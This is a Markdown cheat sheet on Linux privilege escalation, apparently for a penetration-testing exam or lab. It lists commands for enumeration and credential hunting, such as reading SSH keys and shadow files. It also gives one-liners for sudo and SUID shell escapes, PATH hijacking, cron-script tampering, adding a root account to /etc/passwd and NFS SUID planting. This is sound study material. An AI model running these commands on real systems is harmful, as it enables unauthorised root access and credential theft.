# Linux privilege escalation

[← Back to index](../README.md)

> First: **stabilise your shell** (TTY upgrade). Then run an automated enum script **and** the manual checks below — scripts miss things. Check [GTFOBins](https://gtfobins.github.io/) for every binary you can run as root/sudo/SUID.

## Automated enum

```bash
# transfer and run (allowed — enumeration, not auto-exploit)
./linpeas.sh | tee /tmp/lp.txt
# alternatives
./lse.sh -l1 ; ./linux-exploit-suggester.sh ; pspy64   # pspy = watch cron/processes live
```

## Decision flow

```mermaid
flowchart TD
  A["user shell"] --> B["who am i / id / sudo -l"]
  B --> C{"easy win?"}
  C -->|sudo rights| S["sudo -l -> GTFOBins"]
  C -->|SUID binary| U["SUID -> GTFOBins"]
  C -->|cron job| K["writable cron / script"]
  C -->|creds in files| R["reuse / su"]
  C -->|capabilities| P["getcap -> GTFOBins"]
  C -->|kernel/service| X["kernel or service exploit"]
  S --> ROOT["root -> proof.txt"]
  U --> ROOT
  K --> ROOT
  R --> ROOT
  P --> ROOT
  X --> ROOT
```

## Manual checklist

```bash
id; sudo -l                       # sudo rights (NOPASSWD? specific binaries? -> GTFOBins)
uname -a; cat /etc/os-release     # kernel/distro -> exploit-suggester
cat /etc/passwd; ls -la /home/*   # users, readable home dirs, .ssh keys
# SUID / SGID
find / -perm -4000 -type f 2>/dev/null
find / -perm -2000 -type f 2>/dev/null
# capabilities
getcap -r / 2>/dev/null           # cap_setuid, python/perl with caps -> root
# cron
cat /etc/crontab; ls -la /etc/cron.*; ls -la /var/spool/cron
# writable sensitive stuff
find / -writable -type f 2>/dev/null | grep -v proc
find / -perm -o+w -type d 2>/dev/null
# interesting files / creds
grep -rbiE 'password|passwd|pwd|secret|api[_-]?key' /var/www /etc /opt /home 2>/dev/null
cat ~/.bash_history; cat ~/.ssh/id_rsa; env
# running services as root (local-only ports)
ps aux | grep root; netstat -tlnp 2>/dev/null; ss -tlnp
# mounts / NFS
cat /etc/fstab; mount
```

## Common vectors

### sudo
```bash
sudo -l
# NOPASSWD on a GTFOBins binary, e.g.:
sudo vim -c ':!/bin/sh'            sudo find . -exec /bin/sh \; -quit
sudo less /etc/profile  ->  !/bin/sh
sudo awk 'BEGIN{system("/bin/sh")}'
# sudo env / LD_PRELOAD if env_keep set; CVE-2021-3156 (Baron Samedit) if sudo <1.9.5p2; CVE-2019-14287 (sudo -u#-1)
```

### SUID binaries
```bash
# a SUID binary listed on GTFOBins = instant root. Examples:
# find
./suid_find . -exec /bin/sh -p \; -quit
# custom SUID calling a binary without an absolute path -> PATH hijack:
PATH=/tmp:$PATH ; echo '/bin/bash -p' > /tmp/service; chmod +x /tmp/service; /path/to/suid_prog
# SUID bash: /bin/bash -p
```

### Cron jobs
```bash
# a root cron running a world-writable script -> append a reverse shell / copy bash SUID
echo 'cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash' >> /path/writable_cron_script
# wildcard injection (tar/rsync in a cron over a writable dir): create --checkpoint files
```

### Writable /etc/passwd or /etc/shadow
```bash
openssl passwd -1 -salt x pass123        # -> hash
echo 'root2:<hash>:0:0:root:/root:/bin/bash' >> /etc/passwd ; su root2
```

### NFS no_root_squash
```bash
# on Kali (as root), mount the export and plant a SUID shell:
mount -t nfs $IP:/export /mnt/nfs
cp /bin/bash /mnt/nfs/rootbash; chmod +s /mnt/nfs/rootbash
# back on target: /export/rootbash -p   -> root
```

### Kernel exploits (last resort)
```bash
# match EXACT kernel+arch; they can panic the box (lost points). Prefer a service/misconfig first.
searchsploit linux kernel 5.4 ; # DirtyPipe, DirtyCow, PwnKit (CVE-2021-4034 polkit) etc.
```

## After root
```bash
cat /root/proof.txt   # screenshot with `id` and `ip a` visible
# loot for the next host: /root/.ssh, /etc/shadow, DB dumps, config creds
```
